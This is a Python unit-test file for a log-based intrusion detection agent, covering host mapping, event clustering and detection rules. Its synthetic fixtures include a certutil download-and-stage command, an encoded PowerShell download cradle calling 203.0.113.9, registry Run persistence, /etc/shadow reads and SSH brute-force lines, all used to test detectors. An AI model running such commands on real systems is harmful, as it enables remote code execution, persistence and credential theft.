from __future__ import annotations

import base64
import json
import tempfile
import unittest
from pathlib import Path

from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.graph.entity_graph import (
    _CONTAINER_BASENAMES,
    EntityCluster,
    ProcessNode,
    ScenarioEntityGraph,
)
from submission_agent.harness.evidence_basket import EvidenceBasket
from submission_agent.harness.forensic_tools import ForensicToolbox
from submission_agent.novelty.baseline import CrossScenarioBaseline
from submission_agent.novelty.templates import build_template_key, hash_template, normalize_text
from submission_agent.parsers.linux_logs import parse_syslog_record, parse_web_access_record
from submission_agent.schema import (
    CandidateHit,
    IndexedRef,
    NormalizedEvent,
    decode_ps_encoded_command,
)


class TestV8PhaseD(unittest.TestCase):
    def test_d1_dedup_keeps_subclusters_retrievable(self) -> None:
        graph = ScenarioEntityGraph("d1_dedup")
        raw_clusters: list[EntityCluster] = []
        for i in range(1, 8):
            pid = f"ev-{i}"
            ev = NormalizedEvent(
                pid,
                "f",
                i,
                "ecar",
                timestamp=1000.0 + i * 60.0,
                host="wks-1",
                event_type="eCAR:PROCESS:CREATE",
                image_path="C:\\Tools\\probe.exe",
                command_line="probe.exe --ping",
            )
            graph.events[pid] = ev
            raw_clusters.append(
                EntityCluster(
                    cluster_id=f"RAW{i}",
                    hosts=["wks-1"],
                    start_ts=ev.timestamp,
                    end_ts=ev.timestamp,
                    score=3.0 - i * 0.05,
                    event_ids=[pid],
                    seed_ids=[pid],
                    max_rule_score=0.0,
                    signature="wks-1|probe",
                    card_summary=f"[RAW{i}] host=wks-1 | probe",
                    modalities=["ecar"],
                )
            )
        graph.clusters = graph._dedupe_and_rank_clusters(raw_clusters)
        graph.cluster_by_id = {c.cluster_id: c for c in graph.clusters}

        self.assertEqual(len(graph.clusters), 7)
        self.assertTrue(all(c.repeat_count == 7 for c in graph.clusters))
        self.assertGreater(graph.clusters[0].score, graph.clusters[-1].score)

        basket = EvidenceBasket(graph)
        tools = ForensicToolbox(graph, basket)
        out, _, _ = tools.inspect_cluster(cluster_id="C007")
        self.assertIn("inspect_cluster(C007", out)
        self.assertIn("probe.exe", out)

    def test_d2_passive_inbound_hostname_and_time_segmented_ip_mapping(self) -> None:
        base_tmp = Path(".local-output")
        base_tmp.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(dir=base_tmp) as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            (data_dir / "srv-passive").mkdir(parents=True)
            (data_dir / "wks-client").mkdir(parents=True)
            (data_dir / "net-tap").mkdir(parents=True)

            (data_dir / "srv-passive" / "ecar.json").write_text(
                json.dumps(
                    {
                        "timestamp_ms": 1700001000000,
                        "hostname": "srv-passive",
                        "object": "FLOW",
                        "action": "CONNECT",
                        "properties": {
                            "src_ip": "10.0.0.10",
                            "dst_ip": "10.0.0.50",
                            "dst_port": "445",
                            "direction": "INBOUND",
                        },
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            (data_dir / "wks-client" / "windows_event_sysmon.xml").write_text(
                "<Events>\n"
                "<Event><System><EventID>3</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
                "<Computer>wks-client</Computer><TimeCreated SystemTime='2023-11-14T22:30:00Z'/></System>"
                "<EventData><Data Name='Initiated'>false</Data><Data Name='SourceIp'>10.0.0.11</Data>"
                "<Data Name='DestinationIp'>10.0.0.60</Data><Data Name='DestinationPort'>5985</Data></EventData></Event>\n"
                "<Event><System><EventID>3</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
                "<Computer>wks-client</Computer><TimeCreated SystemTime='2023-11-14T22:31:00Z'/></System>"
                "<EventData><Data Name='Initiated'>true</Data><Data Name='SourceIp'>10.0.0.60</Data>"
                "<Data Name='DestinationIp'>10.0.0.70</Data><Data Name='DestinationPort'>445</Data>"
                "<Data Name='DestinationHostname'>db-passive.internal</Data></EventData></Event>\n"
                "</Events>\n",
                encoding="utf-8",
            )
            (data_dir / "net-tap" / "dhcp.json").write_text(
                json.dumps({"ts": 1000.0, "assigned_addr": "10.0.0.80", "host_name": "wks-a.local"})
                + "\n"
                + json.dumps({"ts": 5000.0, "assigned_addr": "10.0.0.80", "host_name": "wks-b.local"})
                + "\n",
                encoding="utf-8",
            )
            idx = {
                "e1": {"filepath": "data/srv-passive/ecar.json", "linenumber": 1},
                "s1": {"filepath": "data/wks-client/windows_event_sysmon.xml", "linenumber": 1},
                "s2": {"filepath": "data/wks-client/windows_event_sysmon.xml", "linenumber": 2},
                "d1": {"filepath": "data/net-tap/dhcp.json", "linenumber": 1},
                "d2": {"filepath": "data/net-tap/dhcp.json", "linenumber": 2},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            bl = CrossScenarioBaseline()
            graph = ScenarioEntityGraph.build(
                scenario_name="d2_test",
                index_path=idx_path,
                data_dir=data_dir,
                baseline=bl,
            )
            self.assertEqual(graph.resolve_ip_host("10.0.0.50"), "srv-passive")
            self.assertEqual(graph.resolve_ip_host("10.0.0.60"), "wks-client")
            self.assertEqual(graph.resolve_ip_host("10.0.0.70"), "db-passive")
            self.assertEqual(graph.resolve_ip_host("10.0.0.80", 1200.0), "wks-a")
            self.assertEqual(graph.resolve_ip_host("10.0.0.80", 5200.0), "wks-b")
            self.assertTrue(graph.is_sensor_host("net-tap"))
            self.assertFalse(graph.is_sensor_host("sensor-not-a-sensor"))

    def test_d3_dir_canonical_host_and_alias_mapping(self) -> None:
        base_tmp = Path(".local-output")
        base_tmp.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(dir=base_tmp) as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            hdir = data_dir / "app-lnx-02.corp.local"
            (hdir / "bash_history").mkdir(parents=True)
            (hdir / "ecar.json").write_text(
                json.dumps(
                    {
                        "timestamp_ms": 1700001000000,
                        "hostname": "ubuntu-prod",
                        "object": "PROCESS",
                        "action": "CREATE",
                        "objectID": "o1",
                        "pid": 100,
                        "principal": "alice",
                        "properties": {"image_path": "/bin/id", "command_line": "id"},
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            (hdir / "syslog.log").write_text(
                "<86>1 2023-11-14T22:30:01Z ubuntu-prod sudo 101 - - alice : USER=root ; COMMAND=/bin/id\n",
                encoding="utf-8",
            )
            (hdir / "bash_history" / "alice.bash_history").write_text("#1700001000\nid\n", encoding="utf-8")
            idx = {
                "p1": {"filepath": "data/app-lnx-02.corp.local/ecar.json", "linenumber": 1},
                "p2": {"filepath": "data/app-lnx-02.corp.local/syslog.log", "linenumber": 1},
                "p3": {"filepath": "data/app-lnx-02.corp.local/bash_history/alice.bash_history", "linenumber": 1},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            graph = ScenarioEntityGraph.build(
                scenario_name="d3_test",
                index_path=idx_path,
                data_dir=data_dir,
                baseline=CrossScenarioBaseline(),
            )
            self.assertEqual({ev.host for ev in graph.events.values()}, {"app-lnx-02"})
            self.assertEqual(graph.resolve_host_name("ubuntu-prod"), "app-lnx-02")

    def test_d4_file_bridge_downward_bfs_expands_payload_children(self) -> None:
        base_tmp = Path(".local-output")
        base_tmp.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(dir=base_tmp) as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            hdir = data_dir / "wks-01"
            hdir.mkdir(parents=True)
            rows = [
                {
                    "timestamp_ms": 1700001000000,
                    "hostname": "wks-01",
                    "object": "PROCESS",
                    "action": "CREATE",
                    "objectID": "o-drop",
                    "pid": 100,
                    "principal": "alice",
                    "properties": {
                        "image_path": "C:\\Windows\\System32\\certutil.exe",
                        "command_line": "certutil.exe -urlcache -f http://203.0.113.5/p.exe C:\\Users\\Public\\stage2.exe",
                    },
                },
                {
                    "timestamp_ms": 1700001001000,
                    "hostname": "wks-01",
                    "object": "FILE",
                    "action": "CREATE",
                    "actorID": "o-drop",
                    "objectID": "f-stage2",
                    "pid": 100,
                    "principal": "alice",
                    "properties": {
                        "image_path": "C:\\Windows\\System32\\certutil.exe",
                        "file_path": "C:\\Users\\Public\\stage2.exe",
                    },
                },
                {
                    "timestamp_ms": 1700001010000,
                    "hostname": "wks-01",
                    "object": "PROCESS",
                    "action": "CREATE",
                    "objectID": "o-stage2",
                    "pid": 200,
                    "principal": "alice",
                    "properties": {
                        "image_path": "C:\\Users\\Public\\stage2.exe",
                        "command_line": "C:\\Users\\Public\\stage2.exe",
                    },
                },
                {
                    "timestamp_ms": 1700001012000,
                    "hostname": "wks-01",
                    "object": "PROCESS",
                    "action": "CREATE",
                    "actorID": "o-stage2",
                    "objectID": "o-child",
                    "pid": 201,
                    "ppid": 200,
                    "principal": "alice",
                    "properties": {
                        "image_path": "C:\\Windows\\System32\\whoami.exe",
                        "parent_image_path": "C:\\Users\\Public\\stage2.exe",
                        "command_line": "whoami.exe",
                    },
                },
            ]
            (hdir / "ecar.json").write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")
            idx = {f"p{i}": {"filepath": "data/wks-01/ecar.json", "linenumber": i} for i in range(1, 5)}
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            bl = CrossScenarioBaseline(num_online_scenarios=3, num_prior_scenarios=3)
            for row in rows[2:]:
                ev = NormalizedEvent(
                    "tmp",
                    "f",
                    1,
                    "ecar",
                    host="wks-01",
                    event_type="eCAR:PROCESS:CREATE",
                    user="alice",
                    image_path=row["properties"]["image_path"],
                    parent_image=row["properties"].get("parent_image_path", ""),
                    command_line=row["properties"]["command_line"],
                )
                tk = build_template_key(ev)
                if tk:
                    bl.prior_df[hash_template(tk)] = 3

            graph = ScenarioEntityGraph.build(
                scenario_name="d4_test",
                index_path=idx_path,
                data_dir=data_dir,
                baseline=bl,
            )
            self.assertTrue(any({"p1", "p2", "p3", "p4"}.issubset(set(c.event_ids)) for c in graph.clusters))

    def test_d5_high_df_requires_avg_count_and_high_score_rule_exempt(self) -> None:
        bl = CrossScenarioBaseline(num_online_scenarios=21, num_prior_scenarios=3)
        h_sparse_shared = hash_template("attack-ttp-in-10-scenarios")
        h_dense_shared = hash_template("bg-cron-in-10-scenarios")
        bl.per_scenario_counts["s1"] = {h_sparse_shared: 1, h_dense_shared: 8}
        bl.online_df[h_sparse_shared] = 11
        bl.online_total[h_sparse_shared] = 12
        bl.online_df[h_dense_shared] = 11
        bl.online_total[h_dense_shared] = 55

        self.assertFalse(bl.is_strong_background("s1", h_sparse_shared))
        self.assertTrue(bl.is_strong_background("s1", h_dense_shared))

        base_tmp = Path(".local-output")
        base_tmp.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(dir=base_tmp) as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            hdir = data_dir / "wks-01"
            hdir.mkdir(parents=True)
            row = {
                "timestamp_ms": 1700001000000,
                "hostname": "wks-01",
                "object": "PROCESS",
                "action": "CREATE",
                "objectID": "o1",
                "pid": 100,
                "principal": "alice",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\net.exe",
                    "command_line": "net.exe use \\\\srv-02\\admin$",
                },
            }
            (hdir / "ecar.json").write_text(json.dumps(row) + "\n", encoding="utf-8")
            idx_path = root / "Label_Index.json"
            idx_path.write_text(
                json.dumps({"p1": {"filepath": "data/wks-01/ecar.json", "linenumber": 1}}),
                encoding="utf-8",
            )
            ev_probe = NormalizedEvent(
                "p1",
                "data/wks-01/ecar.json",
                1,
                "ecar",
                host="wks-01",
                event_type="eCAR:PROCESS:CREATE",
                user="alice",
                image_path="C:\\Windows\\System32\\net.exe",
                command_line="net.exe use \\\\srv-02\\admin$",
            )
            tk = build_template_key(ev_probe)
            assert tk is not None
            bl_bg = CrossScenarioBaseline(num_online_scenarios=3, num_prior_scenarios=3)
            bl_bg.prior_df[hash_template(tk)] = 3
            graph = ScenarioEntityGraph.build(
                scenario_name="d5_exempt",
                index_path=idx_path,
                data_dir=data_dir,
                baseline=bl_bg,
            )
            rule_ids = {h.rule_id for h in graph.rule_hits_by_id.get("p1", ())}
            self.assertIn("LATERAL_REMOTE_EXEC", rule_ids)

    def test_d6_templates_and_hardcoded_naming_removed(self) -> None:
        self.assertEqual(
            normalize_text("C:\\Windows\\System32\\cmd.exe", user="sys"),
            "c:/windows/system#/cmd.exe",
        )
        self.assertEqual(
            normalize_text("cat /dev/null > /tmp/out", user="dev"),
            "cat /dev/null > /tmp/out",
        )
        self.assertEqual(
            normalize_text("/home/alice/run.sh --owner alice", user="alice"),
            "/home/<u>/run.sh --owner <u>",
        )
        for app in ("code.exe", "teams.exe", "webex.exe", "slack.exe", "postman.exe", "outlook.exe"):
            self.assertNotIn(app, _CONTAINER_BASENAMES)

    def test_d7_rule_coverage_and_bruteforce_aggregation(self) -> None:
        b64 = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')".encode("utf-16-le")).decode()
        ev_ps = NormalizedEvent(
            "ps1",
            "f",
            1,
            "sysmon",
            event_type="Sysmon:1",
            command_line=f"powershell.exe -ec {b64}",
        )
        self.assertIn("EXEC_PS_ENCODED", {h.rule_id for h in evaluate_universal_rules(ev_ps)})

        ev_reg = NormalizedEvent(
            "r1",
            "f",
            2,
            "sysmon",
            event_type="Sysmon:13",
            action="13",
            target_path="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
        )
        self.assertIn("PERSIST_REGISTRY_RUN", {h.rule_id for h in evaluate_universal_rules(ev_reg)})

        ev_ecar_reg = NormalizedEvent(
            "r2",
            "f",
            3,
            "ecar",
            event_type="eCAR:REGISTRY:ADD",
            action="ADD",
            target_path="HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\Backdoor",
        )
        self.assertIn("PERSIST_REGISTRY_RUN", {h.rule_id for h in evaluate_universal_rules(ev_ecar_reg)})

        for fp in (
            "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\agent.lnk",
            "/etc/systemd/system/persist.service",
            "/root/.ssh/authorized_keys",
        ):
            ev_fw = NormalizedEvent("fw", "f", 4, "ecar", event_type="eCAR:FILE:CREATE", target_path=fp)
            self.assertIn("PERSIST_FILE_WRITE", {h.rule_id for h in evaluate_universal_rules(ev_fw)})

        ev_sh_bad = NormalizedEvent(
            "sh1",
            "f",
            5,
            "ecar",
            event_type="eCAR:FILE:READ",
            image_path="/usr/bin/python3",
            target_path="/etc/shadow",
        )
        self.assertIn("CRED_SHADOW_ACCESS", {h.rule_id for h in evaluate_universal_rules(ev_sh_bad)})

        ev_sh_ok = NormalizedEvent(
            "sh2",
            "f",
            6,
            "ecar",
            event_type="eCAR:FILE:READ",
            image_path="/usr/sbin/sshd",
            target_path="/etc/shadow",
        )
        self.assertEqual(evaluate_universal_rules(ev_sh_ok), [])

        ev_4720 = NormalizedEvent("u1", "f", 7, "win_security", event_type="WinSec:4720", action="4720", user="backdoor")
        self.assertIn("PERSIST_NEW_USER_4720", {h.rule_id for h in evaluate_universal_rules(ev_4720)})

        ev_inv = parse_syslog_record(
            IndexedRef("inv1", "data/lnx-01/syslog.log", 1),
            {"raw_text": "<86>1 2024-01-01T10:00:01Z lnx-01 sshd 555 - - Invalid user admin from 203.0.113.55 port 50000"},
        )
        self.assertEqual(ev_inv.user, "admin")
        self.assertEqual(ev_inv.src_ip, "203.0.113.55")
        self.assertEqual(ev_inv.extra.get("auth_outcome"), "failed")

        base_tmp = Path(".local-output")
        base_tmp.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(dir=base_tmp) as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            hdir = data_dir / "lnx-01"
            hdir.mkdir(parents=True)
            lines = [
                f"<86>1 2024-01-01T10:00:0{i}Z lnx-01 sshd 555 - - Invalid user u{i} from 203.0.113.55 port {50000 + i}"
                for i in range(1, 7)
            ]
            (hdir / "syslog.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
            idx = {f"bf-{i}": {"filepath": "data/lnx-01/syslog.log", "linenumber": i} for i in range(1, 7)}
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")
            graph = ScenarioEntityGraph.build(
                scenario_name="d7_bf",
                index_path=idx_path,
                data_dir=data_dir,
                baseline=CrossScenarioBaseline(),
            )
            all_rules = {h.rule_id for hits in graph.rule_hits_by_id.values() for h in hits}
            self.assertIn("CRED_AUTH_BRUTEFORCE", all_rules)

    def test_d9_squid_format_removed(self) -> None:
        squid_line = "2024-01-01T10:00:00Z 10.0.0.5 TCP_MISS/200 1234 GET http://example.com/a alice DIRECT/93.184.216.34"
        ev_sq = parse_web_access_record(IndexedRef("sq1", "data/web-01/web_access.log", 1), {"raw_text": squid_line})
        self.assertEqual(ev_sq.event_type, "web_access")
        self.assertEqual(ev_sq.url, "")
        self.assertNotIn("proxy:", ev_sq.summary)

        clf_line = '203.0.113.10 - - [01/Jan/2024:10:00:00 +0000] "GET /index.html HTTP/1.1" 200 512 "-" "curl/8.0"'
        ev_clf = parse_web_access_record(IndexedRef("w1", "data/web-01/web_access.log", 2), {"raw_text": clf_line})
        self.assertEqual(ev_clf.event_type, "web:GET")
        self.assertEqual(ev_clf.url, "/index.html")

    def test_host_cohesion_novel_image_rule_anchor(self) -> None:
        graph = ScenarioEntityGraph("cohesion_anchor")
        graph.events["e-anchor"] = NormalizedEvent(
            "e-anchor", "f", 1, "ecar", timestamp=1000.0, host="wks-a", event_type="eCAR:MODULE:LOAD", image_path="C:\\Users\\a\\loader.exe"
        )
        graph.events["e-unrel-nb"] = NormalizedEvent(
            "e-unrel-nb", "f", 2, "ecar", timestamp=1020.0, host="wks-b", event_type="eCAR:PROCESS:CREATE", image_path="C:\\Users\\b\\updater.exe"
        )
        graph.events["e-unrel-r80"] = NormalizedEvent(
            "e-unrel-r80", "f", 3, "ecar", timestamp=1040.0, host="srv-c", event_type="eCAR:FILE:READ", image_path="/usr/bin/cat", target_path="/etc/shadow"
        )
        anchor_hit = CandidateHit("e-anchor", "u", "EVASION_USER_PATH_DLL_LOAD", 0.80, ("TA0005",))
        other_hit = CandidateHit("e-unrel-r80", "u", "CRED_SHADOW_ACCESS", 0.80, ("TA0006",))
        graph.rule_hits_by_id["e-anchor"] = [anchor_hit]
        graph.rule_hits_by_id["e-unrel-r80"] = [other_hit]
        graph.procs["p-a"] = ProcessNode(
            key="p-a",
            host="wks-a",
            pid="100",
            image="C:\\Users\\a\\loader.exe",
            has_novel_image=True,
            rule_hits=[anchor_hit],
        )
        graph.procs["p-b"] = ProcessNode(
            key="p-b",
            host="wks-b",
            pid="200",
            image="C:\\Users\\b\\updater.exe",
            has_novel_image=True,
            rule_hits=[],
        )
        graph.procs["p-c"] = ProcessNode(
            key="p-c",
            host="srv-c",
            pid="300",
            image="/usr/bin/cat",
            has_novel_image=False,
            rule_hits=[other_hit],
        )

        kept, pruned = graph.host_cohesion_filter(["e-anchor", "e-unrel-nb", "e-unrel-r80"])
        self.assertEqual(kept, ["e-anchor"])
        self.assertEqual(pruned, {"wks-b", "srv-c"})

    def test_ps_encoded_command_decoded_in_prompt_and_card(self) -> None:
        script = "Get-Process | Select-Object -First 3"
        b64 = base64.b64encode(script.encode("utf-16-le")).decode()
        cmd = f"powershell.exe -NoProfile -EncodedCommand {b64}"
        self.assertEqual(decode_ps_encoded_command(cmd), script)

        ev = NormalizedEvent(
            "ps-dec-1",
            "f",
            1,
            "ecar",
            timestamp=1700001000.0,
            host="wks-01",
            event_type="eCAR:PROCESS:CREATE",
            image_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            command_line=cmd,
        )
        line = ev.to_prompt_line()
        self.assertIn("decoded=Get-Process | Select-Object -First 3", line)

        graph = ScenarioEntityGraph("ps_card")
        graph.events["ps-dec-1"] = ev
        graph.procs["p1"] = ProcessNode(
            key="p1",
            host="wks-01",
            pid="101",
            image=ev.image_path,
            command_line=cmd,
            create_ts=ev.timestamp,
        )
        _, card = graph._build_cluster_card(
            cluster_id="C001",
            hosts=["wks-01"],
            evs=[ev],
            pkeys=["p1"],
            uniq_hits=[],
            modalities=["ecar"],
            login_ids=[],
            has_novel_img=False,
            max_novelty=0.8,
            max_rule_score=0.0,
        )
        self.assertIn("[decoded:Get-Process | Select-Object -First 3]", card)


if __name__ == "__main__":
    unittest.main()
